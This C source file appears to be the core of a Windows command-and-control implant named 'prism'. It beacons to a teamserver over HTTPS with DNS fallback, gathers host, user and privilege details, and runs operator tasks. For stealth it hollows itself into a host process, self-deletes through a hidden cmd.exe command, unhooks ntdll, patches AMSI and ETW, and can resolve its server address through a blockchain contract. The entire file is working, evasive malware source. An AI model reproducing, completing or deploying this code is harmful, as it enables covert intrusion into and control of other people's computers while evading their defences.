#include "../include/prism.h"
#include "../include/Structs.h"
#include <intrin.h>

// Decide whether we're running inside a hollowed host process. The loader
// maps a real exe as MEM_IMAGE (section-backed); runpe.c maps our payload
// with VirtualAllocEx (MEM_PRIVATE) and patches PEB.ImageBase to it. So a
// private page at PEB.ImageBase ⇒ we've been hollowed in. Deployment-
// independent (no reliance on the image file name, which the operator
// renames per target) AND base-collision-proof — allocation type, not
// address, is the signal, so a payload whose preferred base equals the
// host's old base can't fool the child into re-hollowing after the host
// is unmapped.
static BOOL prism_is_hollowed(void) {
#ifdef _WIN64
    PPEB peb = (PPEB)__readgsqword(0x60);
#else
    PPEB peb = (PPEB)__readfsdword(0x30);
#endif
    if (!peb) return FALSE;
    PVOID image_base = peb->ImageBase; // Structs.h PEB
    if (!image_base) return FALSE;

    MEMORY_BASIC_INFORMATION mbi = { 0 };
    if (!VirtualQuery(image_base, &mbi, sizeof(mbi)))
        return FALSE; // can't query — assume not hollowed
    return (mbi.Type == MEM_PRIVATE);
}

// All plaintext trace / printf / getchar scaffolding is compiled in ONLY
// when PRISM_DEBUG is defined (off by default). A release build never
// pulls <stdio.h>, never embeds the trace path as a string, and never
// writes beacon state to disk or stdout.
#ifdef PRISM_DEBUG
#include <stdio.h>
#define TRACE_FILE "C:\\Users\\user\\Desktop\\prism\\build\\prism_trace.log"
void trace_write(const char* msg) {
    HANDLE h = CreateFileA(TRACE_FILE,
        FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
        OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD w;
        WriteFile(h, msg, (DWORD)strlen(msg), &w, NULL);
        WriteFile(h, "\r\n", 2, &w, NULL);
        CloseHandle(h);
    }
}
#define LOG(msg) do { trace_write(msg); } while(0)
#define PRISM_PRINTF(...) printf(__VA_ARGS__)
#else
#define LOG(msg) do { (void)(msg); } while(0)
#define PRISM_PRINTF(...) do { } while(0)
#endif

#ifdef PRISM_BUILD_CONFIG
#include "core/build_config.h"
#endif

// EXE builds use the WINDOWS subsystem (no console window) but keep
// `int main` as the entry point via mainCRTStartup. A console window
// would let the user close the implant by clicking the X, and on
// explorer.exe launch it would briefly flash in the taskbar — both
// noisy and fragile. The beacon loop never writes to stdout anyway.
// Must match builder/builder.go, which also passes /SUBSYSTEM:WINDOWS.
#pragma comment(linker, "/SUBSYSTEM:WINDOWS /ENTRY:mainCRTStartup")

// ---------------------------------------------------------------------------
// TLS cert pin (review findings #1, #23)
//
// The builder embeds the teamserver leaf cert's SHA-256. The implant
// refuses to beacon when:
//   - CFG_CERT_PIN_SET is 0 (builder was run without --tls-cert), AND
//   - CFG_INSECURE_TLS_OK is 0 (builder was not run with
//     --allow-insecure-tls, which is the documented "lab only" backdoor).
//
// A silent legacy "trust any cert" mode required an explicit builder
// flag, so a misconfigured operator cannot accidentally ship a beacon
// that a single TLS-terminating proxy can decrypt.
// ---------------------------------------------------------------------------
#ifdef PRISM_BUILD_CONFIG
const BYTE g_cert_pin[32]         = CFG_CERT_PIN;
const BYTE g_cert_pin_set        = (BYTE)CFG_CERT_PIN_SET;
const BYTE g_insecure_tls_ok     = (BYTE)CFG_INSECURE_TLS_OK;
#else
// Manual builds (no PRISM_BUILD_CONFIG): the historical fallback was
// "no pin, accept any cert." We now require an explicit opt-in via
// PRISM_ALLOW_INSECURE_TLS so a developer doesn't accidentally ship a
// dev build to a target.
#pragma message("PRISM_BUILD_CONFIG not set; cert pin is disabled.")
const BYTE g_cert_pin[32]         = { 0 };
const BYTE g_cert_pin_set        = 0;
const BYTE g_insecure_tls_ok     = 0;
#endif

// ---------------------------------------------------------------------------
// Task-id deduplication
//
// The teamserver keeps tasks "in flight" until a result is acknowledged, so a
// dropped HTTPS response or DNS chunk causes the same task to be re-delivered
// on the next beacon. Without dedup the implant would execute it twice. We
// keep a small ring of recently-seen task ids and skip duplicates.
// ---------------------------------------------------------------------------
#define DEDUP_RING_SIZE 64
static DWORD g_dedup_ring[DEDUP_RING_SIZE];
static DWORD g_dedup_pos = 0;

static BOOL dedup_seen(DWORD task_id) {
    if (task_id == 0) return FALSE; // 0 is never a real task id (nextID starts at 1)
    for (DWORD i = 0; i < DEDUP_RING_SIZE; i++) {
        if (g_dedup_ring[i] == task_id) return TRUE;
    }
    g_dedup_ring[g_dedup_pos] = task_id;
    g_dedup_pos = (g_dedup_pos + 1) % DEDUP_RING_SIZE;
    return FALSE;
}

static DWORD calculate_sleep(PRISM_CONFIG* cfg) {
    if (cfg->jitter_pct == 0) return cfg->sleep_ms;

    DWORD jitter_range = (cfg->sleep_ms * cfg->jitter_pct) / 100;
    BYTE rand_byte;
    crypto_rand_bytes(&rand_byte, 1);
    DWORD jitter = (rand_byte * jitter_range) / 255;

    // +/- jitter
    if (rand_byte & 1)
        return cfg->sleep_ms + jitter;
    else
        return (cfg->sleep_ms > jitter) ? cfg->sleep_ms - jitter : cfg->sleep_ms;
}

static void collect_checkin(PRISM_CONFIG* cfg, CHECKIN_DATA* data) {
    memcpy(data->agent_id, cfg->agent_id, AGENT_ID_SIZE);

    OSVERSIONINFOW os = { 0 };
    os.dwOSVersionInfoSize = sizeof(os);
    // RtlGetVersion is the supported replacement for the deprecated
    // GetVersionExW. It returns the true OS version, ignoring the
    // application manifest's GUID-reported version.
    typedef LONG (WINAPI* RtlGetVersion_t)(LPOSVERSIONINFOW);
    RtlGetVersion_t pRtlGetVersion = (RtlGetVersion_t)(void*)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "RtlGetVersion");
    if (pRtlGetVersion) pRtlGetVersion(&os);
    data->os_major = os.dwMajorVersion;
    data->os_minor = os.dwMinorVersion;
    data->os_build = os.dwBuildNumber;

    SYSTEM_INFO si;
    GetSystemInfo(&si);
    data->arch = (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64) ? 1 : 0;

    data->pid = GetCurrentProcessId();

    // Get integrity level from process token
    HANDLE hToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        DWORD len = 0;
        GetTokenInformation(hToken, TokenIntegrityLevel, NULL, 0, &len);
        if (len > 0) {
            PTOKEN_MANDATORY_LABEL label = (PTOKEN_MANDATORY_LABEL)HeapAlloc(GetProcessHeap(), 0, len);
            if (label && GetTokenInformation(hToken, TokenIntegrityLevel, label, len, &len)) {
                data->integrity = *GetSidSubAuthority(label->Label.Sid,
                    *GetSidSubAuthorityCount(label->Label.Sid) - 1);
            }
            if (label) HeapFree(GetProcessHeap(), 0, label);
        }
        CloseHandle(hToken);
    }

    DWORD hostname_len = MAX_COMPUTERNAME_LENGTH + 1;
    GetComputerNameW(data->hostname, &hostname_len);

    DWORD username_len = 256;
    GetUserNameW(data->username, &username_len);

    WCHAR computer_name[256];
    DWORD cn_len = 256;
    if (GetComputerNameExW(ComputerNameDnsDomain, computer_name, &cn_len))
        wcsncpy(data->domain, computer_name, 255);

    // Proof-of-hollow: report the actual process image name, parent PID,
    // and a flag indicating whether we're running inside a hollowed
    // target. The teamserver surfaces these to the operator.
    {
        DWORD img_len = MAX_PATH;
        if (!QueryFullProcessImageNameW(GetCurrentProcess(), 0,
                                        data->image_name, &img_len)) {
            data->image_name[0] = L'\0';
        }
        data->hollowed = prism_is_hollowed() ? 1 : 0;
    }

    {
        // NtQueryInformationProcess via the PEB walker. resolve_init()
        // has already run by the time collect_checkin is called.
        typedef LONG (NTAPI* NtQueryInformationProcess_t)(
            HANDLE, ULONG, PVOID, ULONG, PULONG);
        HMODULE hNtdll = resolve_ntdll();
        if (hNtdll) {
            NtQueryInformationProcess_t pNtQIP =
                (NtQueryInformationProcess_t)resolve_get_proc(
                    hNtdll, "NtQueryInformationProcess");
            if (pNtQIP) {
                PROCESS_BASIC_INFORMATION pbi = { 0 };
                ULONG len = 0;
                if (pNtQIP(GetCurrentProcess(), ProcessBasicInformation, &pbi, sizeof(pbi), &len) == 0) {
                    data->parent_pid = (DWORD)pbi.InheritedFromUniqueProcessId;
                }
            }
        }
    }
}

BOOL prism_init(PRISM_CONFIG* cfg) {
    LOG("prism_init enter");
    if (!resolve_init()) { LOG("resolve_init FAILED"); return FALSE; }
    LOG("resolve_init ok");

    if (cfg->kill_date > 0) {
        FILETIME ft;
        GetSystemTimeAsFileTime(&ft);
        ULARGE_INTEGER now;
        now.LowPart = ft.dwLowDateTime;
        now.HighPart = ft.dwHighDateTime;
        ULONG64 epoch = (now.QuadPart - 116444736000000000ULL) / 10000000ULL;
        if (epoch > cfg->kill_date) {
            LOG("prism_init: kill date expired");
            return FALSE;
        }
    }

    LOG("prism_init: crypto_rand_bytes enter");
    crypto_rand_bytes(cfg->agent_id, AGENT_ID_SIZE);
    LOG("prism_init: crypto_rand_bytes ok");

    LOG("prism_init: evasion_unhook_ntdll enter");
    evasion_unhook_ntdll();
    LOG("prism_init: evasion_unhook_ntdll ok");

    LOG("prism_init: evasion_patch_amsi enter");
    evasion_patch_amsi();
    LOG("prism_init: evasion_patch_amsi ok");

    LOG("prism_init: evasion_patch_etw enter");
    evasion_patch_etw();
    LOG("prism_init: evasion_patch_etw ok");

    LOG("prism_init: syscalls_init enter");
    syscalls_init();
    LOG("prism_init: syscalls_init ok");

    loader_load_static_all();
    LOG("prism_init: loader_load_static_all ok");

    if (cfg->sleep_obf_enabled)
        sleep_obf_init();

    if (!cfg->profile)
        cfg->profile = &g_default_profile;

    LOG("prism_init done");
    return TRUE;
}

void prism_run(PRISM_CONFIG* cfg) {
    LOG("prism_run enter");

    TRANSPORT https_transport, dns_transport;
    transport_https_create(&https_transport);
    transport_dns_create(&dns_transport);
    LOG("prism_run: transports created");

    LOG("prism_run: https_init enter");
    if (!https_transport.init(&https_transport, cfg)) {
        LOG("prism_run: https_init FAILED");
        return;
    }
    LOG("prism_run: https_init ok");

    LOG("prism_run: dns_init enter");
    if (!dns_transport.init(&dns_transport, cfg)) {
        LOG("prism_run: dns_init FAILED");
        https_transport.cleanup(&https_transport);
        return;
    }
    LOG("prism_run: dns_init ok");

    TRANSPORT* active = (cfg->active_transport == TRANSPORT_HTTPS) ? &https_transport : &dns_transport;
    TRANSPORT* fallback = (active == &https_transport) ? &dns_transport : &https_transport;

    CHECKIN_DATA checkin = { 0 };
    LOG("prism_run: collect_checkin enter");
    collect_checkin(cfg, &checkin);
    LOG("prism_run: collect_checkin ok");

    LOG("prism_run: checkin enter");
    if (!active->checkin(active, &checkin)) {
        LOG("prism_run: primary checkin FAILED, trying fallback");
        if (!fallback->checkin(fallback, &checkin)) {
            LOG("prism_run: fallback checkin FAILED, exiting");
            return;
        }
        TRANSPORT* tmp = active;
        active = fallback;
        fallback = tmp;
    }
    LOG("prism_run: checkin ok");

    cfg->running = TRUE;

    while (cfg->running) {
        LOG("loop: get_tasks");
        PBYTE task_data = NULL;
        DWORD task_len = 0;

        BOOL got_tasks = active->get_tasks(active, &task_data, &task_len);
        LOG(got_tasks ? "loop: got_tasks ok" : "loop: got_tasks FAILED");

        if (!got_tasks) {
            // Failover to alternate transport
            got_tasks = fallback->get_tasks(fallback, &task_data, &task_len);
            if (got_tasks) {
                TRANSPORT* tmp = active;
                active = fallback;
                fallback = tmp;
            }
        }

        // Re-select transport if operator switched it
        if (cfg->active_transport == TRANSPORT_HTTPS && active != &https_transport) {
            active = &https_transport;
            fallback = &dns_transport;
        } else if (cfg->active_transport == TRANSPORT_DNS && active != &dns_transport) {
            active = &dns_transport;
            fallback = &https_transport;
        }

        if (got_tasks && task_data && task_len >= sizeof(TASK_HEADER)) {
            DWORD offset = 0;
            while (offset + sizeof(TASK_HEADER) <= task_len) {
                TASK_HEADER* hdr = (TASK_HEADER*)(task_data + offset);
                PBYTE tdata = (hdr->data_len > 0) ? task_data + offset + sizeof(TASK_HEADER) : NULL;

                if (offset + sizeof(TASK_HEADER) + hdr->data_len > task_len) break;

                // Skip tasks we have already executed — the server may re-send
                // unacked tasks and we do not want to run them twice.
                if (!dedup_seen(hdr->task_id)) {
                    task_process(cfg, active, hdr, tdata);
                }
                offset += sizeof(TASK_HEADER) + hdr->data_len;
            }
            HeapFree(GetProcessHeap(), 0, task_data);
        }

        // Kill date re-check each loop
        if (cfg->kill_date > 0) {
            FILETIME ft;
            GetSystemTimeAsFileTime(&ft);
            ULARGE_INTEGER now;
            now.LowPart = ft.dwLowDateTime;
            now.HighPart = ft.dwHighDateTime;
            ULONG64 epoch = (now.QuadPart - 116444736000000000ULL) / 10000000ULL;
            if (epoch > cfg->kill_date) {
                cfg->running = FALSE;
                break;
            }
        }

        LOG(cfg->sleep_obf_enabled ? "loop: sleep_obf enter" : "loop: sleep enter");
        if (cfg->sleep_obf_enabled)
            sleep_obf_sleep(calculate_sleep(cfg));
        else
            Sleep(calculate_sleep(cfg));
        LOG("loop: woke");
    }

    https_transport.cleanup(&https_transport);
    dns_transport.cleanup(&dns_transport);
    LOG("prism_run exiting");
}

void prism_shutdown(PRISM_CONFIG* cfg) {
    cfg->running = FALSE;
}

// Entry point - can be compiled as EXE or DLL
#ifdef PRISM_DLL

static PRISM_CONFIG g_dll_cfg;

static DWORD WINAPI dll_run_thread(LPVOID arg) {
    (void)arg;
    PRISM_CONFIG* cfg = &g_dll_cfg;
    cfg->active_transport = TRANSPORT_HTTPS;
    cfg->sleep_ms         = DEFAULT_SLEEP_MS;
    cfg->jitter_pct       = DEFAULT_JITTER_PCT;
    cfg->https_port       = 443;

    // Development defaults — must be replaced before deployment (build with
    // PRISM_BUILD_CONFIG and a builder-generated build_config.h for real use).
    wcscpy(cfg->https_host,        L"CHANGEME.example.com");
    wcscpy(cfg->https_checkin_uri, L"/api/v1/status");
    wcscpy(cfg->https_task_uri,    L"/api/v1/tasks");
    wcscpy(cfg->https_result_uri,  L"/api/v1/results");
    wcscpy(cfg->https_module_uri,  L"/api/v1/modules");
    wcscpy(cfg->user_agent,        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
    strcpy(cfg->dns_domain, "CHANGEME.example.com");
    memset(cfg->key, 0, AES_KEY_SIZE);

    if (prism_init(cfg)) {
        prism_run(cfg);
    }
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hInstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hInstDLL);
        CreateThread(NULL, 0, dll_run_thread, NULL, 0, NULL);
    }
    return TRUE;
}
#else

#ifdef PRISM_BUILD_CONFIG
// Self-delete the launcher after a successful hollow. A process can't
// DeleteFile() its own mapped image (the loader holds it), so fork a
// hidden cmd that pings briefly to let us exit, then deletes the file.
// Trade-off: a short-lived cmd.exe child. The quieter alternative is
// MoveFileEx(MOVEFILE_DELAY_UNTIL_REBOOT), but that only fires on
// reboot — unreliable when the artifact needs to be gone now.
static void prism_self_delete(const WCHAR* self_path) {
    WCHAR cmd[2 * MAX_PATH];
    if (wsprintfW(cmd,
            L"cmd.exe /c ping 127.0.0.1 -n 2 > nul & del /q \"%ls\"",
            self_path) <= 0)
        return;

    STARTUPINFOW si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(NULL, cmd, NULL, NULL, FALSE,
                   CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread)  CloseHandle(pi.hThread);
}
#endif

int main(void) {
#ifdef PRISM_DEBUG
    DeleteFileA(TRACE_FILE);
#endif
    LOG("main enter");

#ifdef PRISM_BUILD_CONFIG
    // Self-hollow FIRST, before cfg/evm/prism_init. The launcher is a
    // throwaway process: it must not run the evasion sequence, resolve
    // the blockchain C2 address, or beacon. The hollowed child re-enters
    // main(), detects via prism_is_hollowed() that it's already inside
    // the host, and skips this block to proceed to the real init.
    //
    // resolve_init is needed here because runpe.c resolves
    // NtQueryInformationProcess / NtUnmapViewOfSection / NtRead|Write
    // VirtualMemory via the PEB walker. The hollowed child re-runs
    // resolve_init from prism_init; the call is idempotent.
    if (!prism_is_hollowed()) {
        resolve_init();
        LOG("launcher: resolve_init ok");
        WCHAR self_path[MAX_PATH] = { 0 };
        DWORD path_len = GetModuleFileNameW(NULL, self_path, MAX_PATH);
        if (path_len > 0 && path_len < MAX_PATH) {
            // Launcher: read our own PE, hollow into CFG_HOLLOW_TARGET,
            // self-delete, and exit.
            PRISM_PRINTF("main: hollowing PE into %s\n", CFG_HOLLOW_TARGET);
            HANDLE hFile = CreateFileW(self_path, GENERIC_READ, FILE_SHARE_READ,
                                       NULL, OPEN_EXISTING, 0, NULL);
            if (hFile != INVALID_HANDLE_VALUE) {
                DWORD file_size = GetFileSize(hFile, NULL);
                if (file_size != INVALID_FILE_SIZE && file_size > 0) {
                    PBYTE pe_buf = HeapAlloc(GetProcessHeap(), 0, file_size);
                    if (pe_buf) {
                        DWORD bytes_read = 0;
                        if (ReadFile(hFile, pe_buf, file_size, &bytes_read, NULL) &&
                            bytes_read == file_size) {
                            DWORD child_pid = 0;
                            if (runpe_hollow(pe_buf, file_size, CFG_HOLLOW_TARGET, &child_pid)) {
                                HeapFree(GetProcessHeap(), 0, pe_buf);
                                CloseHandle(hFile);
#ifdef PRISM_DEBUG
                                // Debug builds skip self-delete so the
                                // operator can re-run the same binary
                                // across iterations without rebuilding.
                                LOG("hollowing SUCCESS (debug — no self-delete)");
#else
                                prism_self_delete(self_path);
                                LOG("hollowing SUCCESS, launcher self-deleting");
#endif
                                return 0;
                            }
                        }
                        HeapFree(GetProcessHeap(), 0, pe_buf);
                    }
                }
                CloseHandle(hFile);
            }
            // Hollow failed — fall through to a direct beacon. The
            // proof-of-hollow fields in checkin will show hollowed=0,
            // surfacing the OPSEC exposure to the operator.
            LOG("hollowing FAILED, falling through to direct beacon");
        }
    }
#endif

    PRISM_CONFIG cfg = { 0 };
    cfg.active_transport = TRANSPORT_HTTPS;

#ifdef PRISM_BUILD_CONFIG
    // Values from builder-generated build_config.h
    cfg.sleep_ms         = CFG_SLEEP_MS;
    cfg.jitter_pct       = CFG_JITTER_PCT;
    cfg.https_port       = CFG_HTTPS_PORT;
    cfg.kill_date        = CFG_KILL_DATE;
    cfg.sleep_obf_enabled = CFG_SLEEP_OBF;

    wcscpy(cfg.https_host,        CFG_HTTPS_HOST);
    wcscpy(cfg.https_checkin_uri, CFG_CHECKIN_URI);
    wcscpy(cfg.https_task_uri,    CFG_TASK_URI);
    wcscpy(cfg.https_result_uri,  CFG_RESULT_URI);
    wcscpy(cfg.https_module_uri,  CFG_MODULE_URI);
    wcscpy(cfg.user_agent,        CFG_USER_AGENT);

    strcpy(cfg.dns_domain,   CFG_DNS_DOMAIN);
    strcpy(cfg.spoof_parent, CFG_SPOOF_PARENT);

    {
        BYTE key[] = CFG_PSK;
        memcpy(cfg.key, key, AES_KEY_SIZE);
    }

    // EVM blockchain resolution config (empty contract = disabled)
    strcpy(cfg.evm_contract,  CFG_EVM_CONTRACT);
    wcscpy(cfg.evm_rpc_host,  CFG_EVM_RPC_HOST);
    cfg.evm_rpc_port = CFG_EVM_RPC_PORT;
    cfg.evm_chain_id = CFG_EVM_CHAIN_ID;

    // Try blockchain resolution — overrides hardcoded host/port on success.
    // Falls back silently to build_config.h values if chain is unreachable.
    if (cfg.evm_contract[0]) {
        evm_resolve(&cfg);
    }
#else
    // Development defaults — must be replaced before deployment
    cfg.sleep_ms         = DEFAULT_SLEEP_MS;
    cfg.jitter_pct       = DEFAULT_JITTER_PCT;
    cfg.https_port       = 443;

    wcscpy(cfg.https_host,        L"CHANGEME.example.com");
    wcscpy(cfg.https_checkin_uri, L"/api/v1/status");
    wcscpy(cfg.https_task_uri,    L"/api/v1/tasks");
    wcscpy(cfg.https_result_uri,  L"/api/v1/results");
    wcscpy(cfg.https_module_uri,  L"/api/v1/modules");
    wcscpy(cfg.user_agent,        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)");

    strcpy(cfg.dns_domain, "CHANGEME.example.com");

    memset(cfg.key, 0, AES_KEY_SIZE);
#endif

    if (!prism_init(&cfg)) return 1;

    prism_run(&cfg);

#ifdef PRISM_DEBUG
    printf("main: prism_run returned, hit enter to exit\n");
    getchar();
#endif
    return 0;
}
#endif
